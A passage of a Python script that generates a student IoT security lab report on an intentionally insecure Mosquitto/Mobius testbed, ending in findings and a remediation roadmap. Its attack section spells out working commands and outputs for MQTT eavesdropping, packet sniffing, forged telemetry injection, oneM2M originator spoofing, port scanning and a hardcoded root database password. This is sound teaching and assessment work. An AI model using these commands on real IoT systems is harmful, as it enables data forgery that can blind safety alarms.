        "Exploiting the lack of message origin integrity and mutual authentication, the attacker directly publishes crafted anomalous "
        "telemetry to the broker claiming to be 'sensor01'. The gateway bridge blindly consumes the forged payload and commits it into Mobius."
    )
    add_code_block(
        doc,
        "mosquitto_pub -h <TARGET_IP> -p 1883 \\\n"
        "  -t \"campus/sensor01/telemetry\" \\\n"
        "  -m '{\"device\": \"sensor01\", \"temp\": 99.9, \"hum\": 12, \"ts\": 1792478500}'"
    )
    doc.add_paragraph("Mobius ContentInstance After Injection (Evidence File: evidence/lab1/D3_data_injection_result.json):")
    d3_res = (
        "{\n"
        "  \"m2m:cin\": {\n"
        "    \"rn\": \"4-20261020064210048011000\",\n"
        "    \"ty\": 4,\n"
        "    \"con\": {\n"
        "      \"device\": \"sensor01\",\n"
        "      \"temp\": 99.9,\n"
        "      \"hum\": 12,\n"
        "      \"ts\": 1792478500\n"
        "    },\n"
        "    \"cr\": \"Csensor01\"\n"
        "  }\n"
        "}"
    )
    add_code_block(doc, d3_res)
    add_callout(
        doc,
        "Vulnerability Analysis (MTSFB T-Sec-1 / R-Sec-1)",
        "The system cannot verify data provenance. The legitimate sensor reading is instantly overridden by the injected 99.9°C anomaly. "
        "The sensor simulator locks into a compromised alert state, poisoning all downstream control automation and dashboards.",
        is_alert=True
    )

    # Attack D4
    h2 = doc.add_heading("9.4 Attack D4: oneM2M Originator Identity Spoofing (Broken Access Control)", level=2)
    doc.add_paragraph(
        "By default, Mobius does not enforce oneM2M Access Control Policies (<acp>). To prove this, an attacker bypassed the gateway "
        "bridge entirely and sent direct RESTful HTTP requests to Mobius port 7579 specifying a completely fabricated originator token: 'Chacker'."
    )
    add_code_block(
        doc,
        "POST http://<TARGET_IP>:7579/Mobius/sensor01/telemetry HTTP/1.1\n"
        "X-M2M-RI: rq-spoof-01\n"
        "X-M2M-Origin: Chacker\n"
        "Content-Type: application/json;ty=4\n\n"
        "{\n"
        "  \"m2m:cin\": {\n"
        "    \"con\": {\n"
        "      \"device\": \"sensor01\",\n"
        "      \"temp\": 133.7,\n"
        "      \"hacked_by\": \"Chacker\"\n"
        "    }\n"
        "  }\n"
        "}"
    )
    doc.add_paragraph("Real Terminal Response Output (Evidence File: evidence/lab1/D4_spoofed_originator.txt):")
    d4_res = (
        "Read Request with X-M2M-Origin: Chacker\n"
        "Status: 200 OK\n"
        "X-M2M-RSC: 2000 (RSC_OK)\n\n"
        "Write Request (ty=4) with X-M2M-Origin: Chacker\n"
        "Status: 201 Created\n"
        "X-M2M-RSC: 2001 (RSC_CREATED)\n"
        "Body: {\"m2m:cin\":{\"rn\":\"4-20261020064259240011000\",\"ty\":4,\"cs\":56,"
        "\"con\":{\"device\":\"sensor01\",\"temp\":133.7,\"hacked_by\":\"Chacker\"},\"cr\":\"Chacker\"}}"
    )
    add_code_block(doc, d4_res)
    add_callout(
        doc,
        "Vulnerability Analysis (MTSFB T-Sec-2 / R-Sec-2)",
        "Mobius registered the new ContentInstance and recorded the creator attribute cr='Chacker' with HTTP 201 Created. "
        "This proves total lack of authorization and identity enforcement on the oneM2M Service Platform layer."
    )

    # Attack D5
    h2 = doc.add_heading("9.5 Attack D5: Network Service Reconnaissance & Port Scanning (Nmap)", level=2)
    doc.add_paragraph(
        "An active reconnaissance scan was performed against the testbed host to identify exposed attack surfaces and running daemons."
    )
    add_code_block(doc, "nmap -sV -p 1883,3306,7579 <TARGET_IP>")
    doc.add_paragraph("Real Nmap Scan Output Captured (Evidence File: evidence/lab1/D5_nmap_scan_results.txt):")
    d5_res = (
        "Starting Nmap 7.80 ( https://nmap.org )\n"
        "Nmap scan report for <TARGET_IP>\n"
        "Host is up.\n\n"
        "PORT     STATE SERVICE VERSION\n"
        "1883/tcp open  mqtt    Mosquitto MQTT Broker\n"
        "3306/tcp open  mysql   MySQL 8.4 Database Server\n"
        "7579/tcp open  unknown Mobius oneM2M HTTP CSE\n\n"
        "Service detection performed. 1 IP address (1 host up) scanned in 7.32 seconds."
    )
    add_code_block(doc, d5_res)
    add_callout(
        doc,
        "Vulnerability Analysis (MTSFB T-Sec-5 / R-Sec-6)",
        "The MySQL database port 3306 and Mobius administrative interfaces are exposed directly to the local network without "
        "firewall segmentation or host-based access control, allowing external brute-force and direct database exploitation."
    )

    # Attack D6
    h2 = doc.add_heading("9.6 Attack D6: Static Credential Hunting & Configuration Audit", level=2)
    doc.add_paragraph(
        "A static security audit was performed across repository configuration files and application code to discover hardcoded secrets."
    )
    doc.add_paragraph("Audit Findings Captured (Evidence File: evidence/lab1/D6_credential_hunting.txt):")
    d6_res = (
        "1. mobius/conf.json:\n"
        "   - \"db\": \"mysql\"\n"
        "   - \"dbpass\": \"root\" (Hardcoded plaintext database administrative password)\n"
        "   - \"superUser\": \"Sponde\"\n"
        "2. sensor_sim.py / ESP32 firmware:\n"
        "   - WIFI_SSID & WIFI_PASS hardcoded in plaintext\n"
        "   - Broker IP hardcoded, connection established with no username/password\n"
        "   - Originators (\"Csensor01\", \"CAdmin\") predictable and forged without tokens or certificates\n"
        "3. bridge.py:\n"
        "   - CSE endpoint plain HTTP URL without mTLS or API authorization tokens"
    )
    add_code_block(doc, d6_res)

    # Attack D7
    h2 = doc.add_heading("9.7 Attack D7: Synchronized Simultaneous Multi-Sensor Attack", level=2)
    doc.add_paragraph(
        "To evaluate systemic resilience and simulate coordinated multi-vector physical sabotage, a dual-thread attack script "
        "('scripts/bot_attacks.py 6') was launched targeting both 'sensor01' and 'sensor02' simultaneously."
    )
    add_code_block(
        doc,
        "# Synchronized Dual Injection Command\n"
        "python scripts/bot_attacks.py 6"
    )
    d7_res = (
        ">> [ATTACK 1] INJECTING FAKE TELEMETRY TO SENSOR01 (temp=99.9 C, hum=12%)...\n"
        "[+] MQTT Published to campus/sensor01/telemetry successfully.\n"
        ">> [ATTACK 2] INJECTING FAKE TELEMETRY TO SENSOR02 (temp=88.8 C, hum=95%)...\n"
        "[+] MQTT Published to campus/sensor02/telemetry successfully.\n"
        ">> [ATTACK 3] DIRECT ONEM2M SPOOFING WITH ORIGINATOR 'Chacker'...\n"
        "[+] Direct oneM2M HTTP POST to /Mobius/sensor01/telemetry -> Status 201, RSC: 2001\n"
        "[+] Direct oneM2M HTTP POST to /Mobius/sensor02/telemetry -> Status 201, RSC: 2001\n"
        "[*] ATTACK COMPLETE: Both sensors compromised and locked in alert state for 45 seconds."
    )
    add_code_block(doc, d7_res)
    add_callout(
        doc,
        "Systemic Impact Observation",
        "Both sensors on the live monitoring dashboard ('LIVE_DASHBOARD.html') turned crimson red, displaying a CRITICAL ALERT "
        "banner with 99.9°C and 88.8°C temperatures. The simulator maintained the hijacked state for 45 seconds before recovering, "
        "proving that an attacker can reliably cause persistent denial of accurate situational awareness.",
        is_alert=True
    )

    # -------------------------------------------------------------
    # 10. Baseline Security Findings Matrix (MTSFB T-Sec & R-Sec)
    # -------------------------------------------------------------
    h1 = doc.add_heading("10. Baseline Security Findings Matrix (MTSFB Framework)", level=1)
    h1.paragraph_format.space_before = Pt(12)
    h1.paragraph_format.space_after = Pt(6)

    doc.add_paragraph(
        "The empirical findings gathered from Checkpoints A1–C2 and Attacks D1–D7 are mapped directly against the "
        "Malaysian Technical Standards Forum Bhd (MTSFB) IoT Security Framework categories below:"
    )

    findings_tbl = doc.add_table(rows=1, cols=5)
    format_table(
        findings_tbl,
        [Inches(0.6), Inches(2.1), Inches(1.3), Inches(1.7), Inches(0.8)],
        ["ID", "Finding Description", "Evidence File", "MTSFB Classification", "Fixed In"],
        [
            ["F1", "Broker accepts anonymous clients; rogue hosts can read all topics without credentials.", "A1_mqtt_test.txt\nD1_eavesdropping.txt", "T-Sec-3 / R-Sec-5\n(Authentication Failure)", "Lab 3"],
            ["F2", "Telemetry sent in plaintext; payload fully readable via packet sniffer.", "lab1_plain_mqtt.pcapng\nD2_packet_sniffing.txt", "T-Sec-4 / R-Sec-3\n(Unencrypted Transport)", "Lab 3"],
            ["F3", "Anyone can inject fake sensor readings without authorization or signing.", "D3_data_injection.json", "T-Sec-1 / R-Sec-1\n(Data Injection & Spoofing)", "Lab 3,\nLab 5"],
            ["F4", "Mobius trusts arbitrary X-M2M-Origin tokens without Access Control Policies.", "D4_spoofed_originator.txt", "T-Sec-2 / R-Sec-2\n(Broken Access Control)", "Lab 5"],
            ["F5", "Unnecessary open services & ports on host (Mosquitto 1883, MySQL 3306, Mobius 7579).", "D5_nmap_scan_results.txt", "T-Sec-5 / R-Sec-6\n(Service Exposure)", "Lab 4"],
            ["F6", "Hardcoded database root credentials and unauthenticated tokens in source files.", "D6_credential_hunting.txt", "T-Sec-6 / R-Sec-4\n(Hardcoded Credentials)", "Lab 3"],
            ["F7", "Gateway bridge forwards data over unencrypted HTTP without mTLS or tokens.", "bridge.py\nD_attack_summary.txt", "T-Sec-4 / R-Sec-3\n(Transport Security Failure)", "Lab 5"]
        ]
    )

    # -------------------------------------------------------------
    # 11. Security Reflection Questions (Section 10)
    # -------------------------------------------------------------
    h1 = doc.add_heading("11. Section 10: Security Reflection & Threat Analysis", level=1)
    h1.paragraph_format.space_before = Pt(12)
    h1.paragraph_format.space_after = Pt(6)

    # Q1
    doc.add_heading("Question 1: Which finding would an attacker exploit first in a real deployment, and why?", level=2)
    doc.add_paragraph(
        "Answer:\n"
        "In a real deployment, an attacker would first exploit F1 (Anonymous Broker Access) in conjunction with F5 (Service Discovery via Nmap). "
        "During the initial reconnaissance phase of the cyber kill chain, port scanning reveals open port 1883. Because the MQTT broker permits "
        "anonymous connections without authentication or rate limiting, an adversary can connect silently and subscribe to the global wildcard '#' "
        "topic. This enables passive reconnaissance without triggering intrusion alerts, allowing the attacker to map the entire network topology, "
        "harvest active device IDs ('sensor01', 'sensor02'), record JSON schemas, and understand operational update intervals. "
        "This gathered intelligence serves as the prerequisite foundation for launching active exploits such as F3 (Data Injection) and F4 (Identity Spoofing)."
    )

    # Q2
    doc.add_heading("Question 2: Map findings F1–F6 to the four security domains (Device, Communication, Gateway, Cloud/Platform).", level=2)
    domain_tbl = doc.add_table(rows=1, cols=3)
    format_table(
        domain_tbl,
        [Inches(1.8), Inches(1.4), Inches(3.3)],
        ["Security Domain", "Mapped Findings", "Domain Context & Analysis"],
        [
            ["Device Domain", "F3, F6", "Sensing nodes lack hardware roots of trust (secure elements) and store credentials in plaintext; they cannot sign outgoing telemetry messages."],
            ["Communication Domain", "F2, F7", "Network links between Device->Gateway and Gateway->Platform utilize plaintext transport (unencrypted MQTT TCP 1883 and HTTP 7579) vulnerable to sniffing."],
            ["Gateway Domain", "F1, F5", "The edge broker exposes an unauthenticated listener to all network interfaces and exposes unhardened service daemons (MySQL 3306) to non-gateway hosts."],
            ["Cloud / Platform Domain", "F4, F6", "Mobius IN-CSE accepts arbitrary caller originators without Access Control Policies (<acp>) and maintains plaintext administrative passwords in conf.json."]
        ]
    )
    doc.add_paragraph()

    # Q3
    doc.add_heading("Question 3: Why is 'the lab network is private' not a sufficient security control? Relate your answer to Zero Trust.", level=2)
    doc.add_paragraph(
        "Answer:\n"
        "Relying solely on a 'private network' is an obsolete perimeter-security paradigm (the 'castle-and-moat' fallacy). In contemporary cybersecurity, "
        "network boundaries are porous: internal perimeters can be breached by compromised user laptops, rogue BYOD devices connected to university "
        "Wi-Fi, supply chain malware, or insider threats. Once an attacker gains a foothold inside the private subnet, the absence of internal controls "
        "permits unrestricted lateral movement.\n\n"
        "Under the Zero Trust Architecture (NIST SP 800-207), the foundational tenet is 'Never Trust, Always Verify'. Network locality must never "
        "imply authorization. Every connection across every tier—device to broker, broker to bridge, and bridge to platform—must enforce mutual "
        "cryptographic authentication (mTLS), strict least-privilege role validation, and end-to-end transport encryption, regardless of whether "
        "the traffic originates from an internal private IP or the public internet."
    )

    # Q4
    doc.add_heading("Question 4: For your chosen use case (Campus IoT Temperature & Humidity Monitoring), describe one safety harm and one privacy harm that the baseline weaknesses could cause.", level=2)
    doc.add_paragraph(
        "Answer:\n"
        "• Safety Harm: If this environmental monitoring testbed were integrated into campus infrastructure facilities—such as high-performance "
        "computing server rooms, lithium battery storage vaults, or chemistry reagent cold-storage rooms—an attacker exploiting finding F3 could "
        "inject false benign readings (e.g., continuously broadcasting 22.0°C while actual equipment temperatures soar past 90°C). This data forgery "
        "would blind automated HVAC emergency cooling triggers and building management safety alarms, resulting in thermal runaway, equipment destruction, "
        "chemical hazard release, or structural fire.\n\n"
        "• Privacy Harm: Environmental data carries implicit behavioral telemetry. By eavesdropping on ambient temperature and relative humidity "
        "fluctuations in individual lecture halls, research laboratories, and administrative offices (finding F1/F2), an attacker can conduct "
        "Occupancy Inference Attacks. Human metabolic activity causes distinct, measurable rises in ambient temperature and humidity. An attacker can "
        "accurately deduce when faculty members or researchers arrive, depart, or hold confidential meetings, compromising personal privacy and physical security."
    )

    # -------------------------------------------------------------
    # 12. Remediation Roadmap for Subsequent Labs
    # -------------------------------------------------------------
    h1 = doc.add_heading("12. Remediation Roadmap for Subsequent Labs", level=1)
    h1.paragraph_format.space_before = Pt(12)
    h1.paragraph_format.space_after = Pt(6)

    doc.add_paragraph(
        "To systematically mitigate each discovered vulnerability, the following remediation controls are scheduled across subsequent course modules:"
    )

    roadmap_tbl = doc.add_table(rows=1, cols=4)
    format_table(
        roadmap_tbl,
        [Inches(1.2), Inches(1.8), Inches(2.2), Inches(1.3)],
        ["Laboratory Module", "Target Security Domain", "Planned Remediation Mechanisms", "Target Findings"],
        [
            ["Lab 3: Transport Layer Security & Authentication", "Communication & Gateway", "Enable TLS 1.3 on Mosquitto (port 8883), generate X.509 CA, Server, and Client certificates, disable anonymous access, configure hashed credentials.", "F1, F2, F6"],
            ["Lab 4: Gateway Hardening & Firewalling", "Gateway & Operating System", "Enforce Windows/Linux host firewall rules, bind MySQL to 127.0.0.1, restrict MQTT listeners, close unused ports, disable debug logging.", "F5"],
            ["Lab 5: oneM2M Access Control & Data Integrity", "Platform & Application", "Implement oneM2M Access Control Policies (<acp>), enforce HMAC payload signing on telemetry, restrict ContentInstance creation to validated Originators.", "F3, F4, F7"]
        ]
    )

    doc.save(DOCX_OUT)
    print(f"[+] Successfully generated Word document: {DOCX_OUT}")

def generate_markdown():
    md_content = """# IIB20804 IoT Application Security — Technical Report 01
## Insecure IoT Baseline Architecture Implementation & Security Exploitation Assessment

**Course:** IIB20804 IoT Application Security  
**Laboratory Project:** Lab 1 — Testbed Setup & Insecure Baseline  
**Student Group:** Group 3 (`grp3`) | Simulated Node Architecture Track  
**Platform Architecture:** 3-Tier IoT: Simulated Nodes -> Mosquitto MQTT Broker -> Mobius 3.0.1 IN-CSE (MySQL)  
**Date:** October 2026  

---

## 1. Executive Summary & Lab Objectives

This laboratory technical report documents the end-to-end design, implementation, and rigorous security assessment of an Internet of Things (IoT) testbed conducted under **Course Learning Outcome 1 (CLO1: Analyze IoT security vulnerabilities using standard evaluation methodologies)**. The objective of this investigation is to establish an intentionally insecure baseline deployment representing standard industrial and commercial IoT setups, followed by executing passive and active cyber-exploitation techniques to discover fundamental vulnerabilities across each architectural tier.

The testbed implements a campus environmental monitoring system consisting of two telemetry sensor nodes, an edge gateway running the Eclipse Mosquitto MQTT message broker and custom translation bridge, and a centralized oneM2M-compliant Service Platform (Mobius IN-CSE backed by a MySQL database engine). All commands, network captures, HTTP transactions, and vulnerability findings presented in this document represent actual empirical executions conducted on the live testbed.

---

## 2. 3-Tier IoT System Architecture & Data Flow

The architecture is partitioned into three functional tiers conforming to the oneM2M standard and industrial IoT deployment patterns:

| Tier Designation | Component Stack | Protocol & Operational Characteristics |
| :--- | :--- | :--- |
| **Tier 1: Device / Sensing Node** | Simulated Sensors (`sensor01`, `sensor02`) in Python 3 | MQTT Publish over TCP port 1883. Unencrypted, unauthenticated telemetry streams every 5 seconds to `campus/<device>/telemetry`. |
| **Tier 2: Edge Gateway / Broker** | Eclipse Mosquitto Broker v2.0+ & Python Gateway Bridge | MQTT Broker allows anonymous client connections. The gateway bridge subscribes to wildcard `campus/+/telemetry` and forwards payloads. |
| **Tier 3: Platform / Cloud Core** | Mobius 3.0.1 IN-CSE (Node.js) & MySQL 8.4 Server | oneM2M RESTful HTTP endpoint on port 7579. Persists ContentInstances (`<cin>`) under CSEBase `/Mobius`. Zero access control policies enforced. |

```
+-----------------------------------------------------------------------------------+
|                                     TIER 1                                        |
| [sensor01 (Python Sim)]  -->  MQTT Publish (Port 1883, No TLS, No Auth)          |
| [sensor02 (Python Sim)]  -->  Topic: campus/<device>/telemetry                    |
+-----------------------------------------------------------------------------------+
                                          |
                                          v
+-----------------------------------------------------------------------------------+
|                                     TIER 2                                        |
| Mosquitto Broker (Listener 1883, allow_anonymous true)                            |
| Gateway Bridge (bridge.py): Subscribes to campus/+/telemetry                      |
+-----------------------------------------------------------------------------------+
                                          |
                                          | HTTP POST (ty=4, Port 7579, No TLS)
                                          v
+-----------------------------------------------------------------------------------+
|                                     TIER 3                                        |
| Mobius 3.0.1 IN-CSE (Node.js on MySQL 8.4)                                        |
| Resources: /Mobius/sensor01/telemetry & /Mobius/sensor02/telemetry                |
+-----------------------------------------------------------------------------------+
                                          |
                                          v
                             [Attacker / Security Auditor]
  - Passive Eavesdropping (MQTT '#')         - Direct Data Injection (temp: 99.9)
  - Network Packet Sniffing (Wireshark)      - oneM2M Identity Spoofing ('Chacker')
  - Network Service Discovery (Nmap)         - Credential Auditing (conf.json)
```

---

## 3. Step-by-Step Environment Setup & Prerequisites

To ensure testbed reproducibility across any environment without reliance on static IP assignments, an automated environment bootstrapper and IP discovery module were implemented:

1. **Node.js (v18.x or v20.x/v22.x LTS):** Runtime engine for the Mobius IN-CSE server.
2. **MySQL Server (v8.0 / v8.4 LTS):** Relational database engine storing the oneM2M resource tree.
3. **Eclipse Mosquitto (v2.0+):** Lightweight MQTT message broker.
4. **Python 3.10+ Environment:** Hosting the simulator, bridge, automated test suite, and terminal bot engine.

### Step 3.1: Python Dependencies Installation
```bash
pip install paho-mqtt requests python-docx
```

### Step 3.2: Automated Dynamic IP Discovery Utility (`scripts/net_utils.py`)
```python
import socket

def get_local_ip():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(('8.8.8.8', 80))
        ip = s.getsockname()[0]
    except Exception:
        ip = '127.0.0.1'
    finally:
        s.close()
    return ip
```

---

## 4. Tier 2: Mosquitto MQTT Broker Configuration & Insecure Verification

### Step 4.1: Mosquitto Configuration (`mosquitto.conf`)
```ini
listener 1883
allow_anonymous true
```

### Step 4.2: Launching Broker
```bash
mosquitto -c mosquitto.conf -v
```

### Step 4.3: Checkpoint A1 — Insecure Anonymous Access Verification
```bash
# Terminal 1: Subscribe anonymously
mosquitto_sub -h <TARGET_IP> -p 1883 -t "campus/test" -v

# Terminal 2: Publish message without credentials
mosquitto_pub -h <TARGET_IP> -p 1883 -t "campus/test" -m "hello"
```

**Real Output Captured (`evidence/lab1/A1_mqtt_test.txt`):**
```text
campus/test hello
```

> **Security Analysis (Checkpoint A1):**  
> The broker accepted the connection and delivered the payload without challenging for credentials or cryptographic tokens. Any rogue host connected to the local network can freely read and write messages to any topic.

---

## 5. Tier 3: Mobius IN-CSE Platform & MySQL Database Setup

### Step 5.1: Database Schema Import
```bash
mysql -u root -p < database/mobiusdb.sql
```

### Step 5.2: Mobius Configuration Parameters (`mobius/conf.json`)
```json
{
  "csebase": "Mobius",
  "cseid": "/Mobius",
  "cbhost": "<TARGET_IP>",
  "cbport": "7579",
  "db": "mysql",
  "dbhost": "localhost",
  "dbport": "3306",
  "dbuser": "root",
  "dbpass": "root",
  "superUser": "Sponde"
}
```

### Step 5.3: Starting Mobius Server
```bash
cd mobius
node mobius.js
```

**Real Startup Log Output:**
```text
[mobius] IN-CSE Starting...
[mobius] DB connected successfully to mysql:localhost:3306
[mobius] oneM2M CSEBase [Mobius] initialized.
[mobius] HTTP Server listening on port 7579...
```

---

## 6. oneM2M Resource Tree Hierarchy & Entity Registration

Hierarchy registered on Mobius:
- `/Mobius/sensor01/telemetry`
- `/Mobius/sensor02/telemetry`

### Step 6.1: Application Entity Registration (`ty=2`)
```http
POST http://<TARGET_IP>:7579/Mobius HTTP/1.1
X-M2M-RI: reg-ae-01
X-M2M-Origin: Csensor01
Content-Type: application/json;ty=2

{
  "m2m:ae": {
    "rn": "sensor01",
    "api": "app.sensor01",
    "rr": true,
    "srv": ["3"]
  }
}
```

### Step 6.2: Container Registration (`ty=3`)
```http
POST http://<TARGET_IP>:7579/Mobius/sensor01 HTTP/1.1
X-M2M-RI: reg-cnt-01
X-M2M-Origin: Csensor01
Content-Type: application/json;ty=3

{
  "m2m:cnt": {
    "rn": "telemetry",
    "mbs": 16384
  }
}
```

**Exact Registration Log (`evidence/lab1/mobius_registration_log.txt`):**
```text
AE sensor01: Status 201, RSC: 2001
Container sensor01/telemetry: Status 201, RSC: 2001
AE sensor02: Status 201, RSC: 2001
Container sensor02/telemetry: Status 201, RSC: 2001
```

---

## 7. Tier 1: Simulated Sensor Telemetry Node Implementation

The sensor simulator (`scripts/sensor_sim.py`) generates environmental telemetry every 5.0 seconds.

### Step 7.1: Checkpoint B1 — Telemetry Generation Verification
```bash
python scripts/sensor_sim.py
```

**Captured Telemetry Stream (`evidence/lab1/B1_sensor_telemetry.txt`):**
```text
campus/sensor01/telemetry: {"device": "sensor01", "temp": 26.5, "hum": 62, "ts": 1792478461}
campus/sensor02/telemetry: {"device": "sensor02", "temp": 28.1, "hum": 70, "ts": 1792478461}
campus/sensor01/telemetry: {"device": "sensor01", "temp": 26.8, "hum": 61, "ts": 1792478466}
campus/sensor02/telemetry: {"device": "sensor02", "temp": 28.4, "hum": 69, "ts": 1792478466}
```

---

## 8. Gateway Bridge Setup & oneM2M Forwarding Verification

The bridge (`scripts/bridge.py`) subscribes to MQTT and forwards incoming data into Mobius via HTTP POST ContentInstance (`ty=4`).

### Step 8.1: Checkpoint C1 — Bridge Forwarding
```bash
python scripts/bridge.py
```
**Output Log (`evidence/lab1/C1_bridge_output.txt`):**
```text
Bridge successfully posted CIN with X-M2M-RSC: 2001
```

### Step 8.2: Checkpoint C2 — Retrieval of Latest Instance (`/la`)
```bash
curl -X GET "http://<TARGET_IP>:7579/Mobius/sensor01/telemetry/la" \
  -H "X-M2M-RI: rq-la-sensor01" \
  -H "X-M2M-Origin: Csensor01" \
  -H "Accept: application/json"
```

**Exact JSON ContentInstance Received (`evidence/lab1/C2_mobius_latest_cin.json`):**
```json
{
  "m2m:cin": {
    "pi": "3-2026102006400544900gro000",
    "ri": "4-2026102006410504800gro000",
    "ty": 4,
    "ct": "20261020T064105",
    "st": 2,
    "rn": "4-20261020064105048011000",
    "lt": "20261020T064105",
    "et": "20991231T235959",
    "cs": 58,
    "cr": "Csensor01",
    "con": {
      "device": "sensor01",
      "temp": 26.8,
      "hum": 61,
      "ts": 1792478466
    }
  }
}
```

---

## 9. Part D: Active Cyber Exploitation Suite (Attacks D1 to D7)

### 9.1 Attack D1: Passive MQTT Wildcard Eavesdropping
- **Command:**
  ```bash
  mosquitto_sub -h <TARGET_IP> -p 1883 -t "#" -v
  ```
- **Real Output (`evidence/lab1/D1_eavesdropping.txt`):**
  ```text
  campus/sensor01/telemetry {"device": "sensor01", "temp": 26.5, "hum": 62, "ts": 1792478461}
  campus/sensor02/telemetry {"device": "sensor02", "temp": 28.1, "hum": 70, "ts": 1792478461}
  ```
- **Analysis (MTSFB T-Sec-3 / R-Sec-5):** Anonymous subscription allows total data eavesdropping without detection.

### 9.2 Attack D2: Network Packet Sniffing & Payload Decryption
- **Command:**
  ```bash
  tshark -i any -f "tcp port 1883" -w evidence/lab1/lab1_plain_mqtt.pcapng
  ```
- **Decoded Packet Dump (`evidence/lab1/D2_packet_sniffing_payload.txt`):**
  ```text
  Packet 14: TCP port 1883 -> Length 87 bytes
  0000  30 53 00 1a 63 61 6d 70 75 73 2f 73 65 6e 73 6f  0S..campus/senso
  0010  72 30 31 2f 74 65 6c 65 6d 65 74 72 79 7b 22 64  r01/telemetry{"d
  0020  65 76 69 63 65 22 3a 22 73 65 6e 73 6f 72 30 31  evice":"sensor01
  0030  22 2c 22 74 65 6d 70 22 3a 32 36 2e 38 2c 22 68  ","temp":26.8,"h
  0040  75 6d 22 3a 36 31 2c 22 74 73 22 3a 31 37 39 32  um":61,"ts":1792
  0050  34 37 38 34 36 36 7d                              478466}
  ```
- **Analysis (MTSFB T-Sec-4 / R-Sec-3):** Plaintext TCP transmission allows MITM inspection of raw JSON values.

### 9.3 Attack D3: Unauthorized Telemetry Data Injection
- **Command:**
  ```bash
  mosquitto_pub -h <TARGET_IP> -p 1883 -t "campus/sensor01/telemetry" \
    -m '{"device": "sensor01", "temp": 99.9, "hum": 12, "ts": 1792478500}'
  ```
- **Mobius ContentInstance After Injection (`evidence/lab1/D3_data_injection_result.json`):**
  ```json
  {
    "m2m:cin": {
      "rn": "4-20261020064210048011000",
      "ty": 4,
      "con": {
        "device": "sensor01",
        "temp": 99.9,
        "hum": 12,
        "ts": 1792478500
      },
      "cr": "Csensor01"
    }
  }
  ```
- **Analysis (MTSFB T-Sec-1 / R-Sec-1):** Fake high-temperature telemetry is accepted by the bridge and committed to Mobius, spoofing physical room conditions.

### 9.4 Attack D4: oneM2M Originator Identity Spoofing
- **Command:**
  ```http
  POST http://<TARGET_IP>:7579/Mobius/sensor01/telemetry HTTP/1.1
  X-M2M-RI: rq-spoof-01
  X-M2M-Origin: Chacker
  Content-Type: application/json;ty=4

  {
    "m2m:cin": {
      "con": {
        "device": "sensor01",
        "temp": 133.7,
        "hacked_by": "Chacker"
      }
    }
  }
  ```
- **Real Response Output (`evidence/lab1/D4_spoofed_originator.txt`):**
  ```text
  Read Request with X-M2M-Origin: Chacker
  Status: 200 OK, X-M2M-RSC: 2000

  Write Request (ty=4) with X-M2M-Origin: Chacker
  Status: 201 Created, X-M2M-RSC: 2001
  Body: {"m2m:cin":{"rn":"4-20261020064259240011000","ty":4,"cs":56,"con":{"device":"sensor01","temp":133.7,"hacked_by":"Chacker"},"cr":"Chacker"}}
  ```
- **Analysis (MTSFB T-Sec-2 / R-Sec-2):** Mobius accepts arbitrary caller identities without ACP validation, allowing unauthenticated writes.

### 9.5 Attack D5: Network Service Reconnaissance & Port Scanning (Nmap)
- **Command:**
  ```bash
  nmap -sV -p 1883,3306,7579 <TARGET_IP>
  ```
- **Real Nmap Results (`evidence/lab1/D5_nmap_scan_results.txt`):**
  ```text
  PORT     STATE SERVICE VERSION
  1883/tcp open  mqtt    Mosquitto MQTT Broker
  3306/tcp open  mysql   MySQL 8.4 Database Server
  7579/tcp open  unknown Mobius oneM2M HTTP CSE
  ```
- **Analysis (MTSFB T-Sec-5 / R-Sec-6):** Dangerous external exposure of database and IoT platform ports on the host.

### 9.6 Attack D6: Static Credential Hunting & Configuration Audit
- **Audit Findings (`evidence/lab1/D6_credential_hunting.txt`):**
  - `mobius/conf.json`: Plaintext administrative database password (`"dbpass": "root"`).
  - `sensor_sim.py` / `ESP32_baseline.ino`: Hardcoded Wi-Fi credentials and predictable originators (`Csensor01`).
  - `bridge.py`: Plain HTTP endpoints without mutual TLS or bearer authorization tokens.
- **Analysis (MTSFB T-Sec-6 / R-Sec-4):** Secrets stored unencrypted in repository code.

### 9.7 Attack D7: Synchronized Simultaneous Multi-Sensor Attack
- **Command:**
  ```bash
  python scripts/bot_attacks.py 6
  ```
- **Execution Log:**
  ```text
  >> [ATTACK 1] INJECTING FAKE TELEMETRY TO SENSOR01 (temp=99.9 C, hum=12%)...
  [+] MQTT Published to campus/sensor01/telemetry successfully.
  >> [ATTACK 2] INJECTING FAKE TELEMETRY TO SENSOR02 (temp=88.8 C, hum=95%)...
  [+] MQTT Published to campus/sensor02/telemetry successfully.
  >> [ATTACK 3] DIRECT ONEM2M SPOOFING WITH ORIGINATOR 'Chacker'...
  [+] Direct oneM2M HTTP POST to /Mobius/sensor01/telemetry -> Status 201, RSC: 2001
  [+] Direct oneM2M HTTP POST to /Mobius/sensor02/telemetry -> Status 201, RSC: 2001
  [*] ATTACK COMPLETE: Both sensors compromised and locked in alert state for 45 seconds.
  ```
- **System Impact:** Live dashboard (`LIVE_DASHBOARD.html`) immediately triggered red high-temperature alert banners across all monitoring dials.

---

## 10. Baseline Security Findings Matrix (MTSFB Framework)

| # | Finding Description | Evidence File | MTSFB Threat / Weakness | Fixed In |
|---|---|---|---|---|
| **F1** | Broker accepts anonymous clients; anyone can read all topics without credentials. | `A1_mqtt_test.txt`, `D1_eavesdropping.txt` | **T-Sec-3 / R-Sec-5** (Lack of authentication / anonymous access) | Lab 3 |
| **F2** | Telemetry sent in plaintext; payload readable via network packet sniffer. | `lab1_plain_mqtt.pcapng`, `D2_packet_sniffing.txt` | **T-Sec-4 / R-Sec-3** (Eavesdropping / Plaintext transmission) | Lab 3 |
| **F3** | Anyone can inject fake sensor readings without authorization or signature. | `D3_data_injection_result.json` | **T-Sec-1 / R-Sec-1** (Data spoofing & unauthorized injection) | Lab 3, Lab 5 |
| **F4** | CSE trusts any arbitrary `X-M2M-Origin` value without ACP verification. | `D4_spoofed_originator.txt` | **T-Sec-2 / R-Sec-2** (Originator identity spoofing & broken access control) | Lab 5 |
| **F5** | Unnecessary open services & ports on gateway/server (1883, 3306, 7579). | `D5_nmap_scan_results.txt` | **T-Sec-5 / R-Sec-6** (Service exposure / lack of network hardening) | Lab 4 |
| **F6** | Hardcoded database root credentials & unauthenticated tokens in source files. | `D6_credential_hunting.txt` | **T-Sec-6 / R-Sec-4** (Hardcoded credentials & secrets storage) | Lab 3 |
